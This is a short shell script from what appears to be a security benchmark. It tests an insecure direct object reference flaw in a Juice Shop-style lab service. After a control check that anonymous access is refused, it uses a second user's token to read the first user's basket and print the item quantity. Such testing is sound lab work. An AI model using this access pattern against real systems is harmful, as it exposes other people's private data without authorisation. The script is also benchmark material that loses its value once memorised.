#!/bin/sh
# Ideolect · Securenetes | securenetes-bench | SPDX-License-Identifier: Apache-2.0 | (c) 2026 Mahammadali Palsaniya (Ideolect)
# IDOR: user_b reads user_a's basket and its fresh random line quantity.
set -eu
B=${BASE:-http://juice:3000}
CODE=$(curl -sS --max-time 10 -o /dev/null -w '%{http_code}' "$B/rest/basket/$BASKET_ID")
[ "$CODE" = 401 ] || { echo "CONTROL_FAILED anon=$CODE"; exit 2; }
curl -sS --max-time 10 -o /dev/null "$B/api/Products/1" -H "Authorization: Bearer $USER_B_TOKEN"
echo 'CONTROL_OK'
BODY=$(curl -sS --max-time 10 "$B/rest/basket/$BASKET_ID" -H "Authorization: Bearer $USER_B_TOKEN")
QTY=$(printf '%s' "$BODY" | grep -o '"quantity":[0-9]*' | tail -1 | cut -d: -f2)
printf 'BASKET_QTY=%s\n' "$QTY"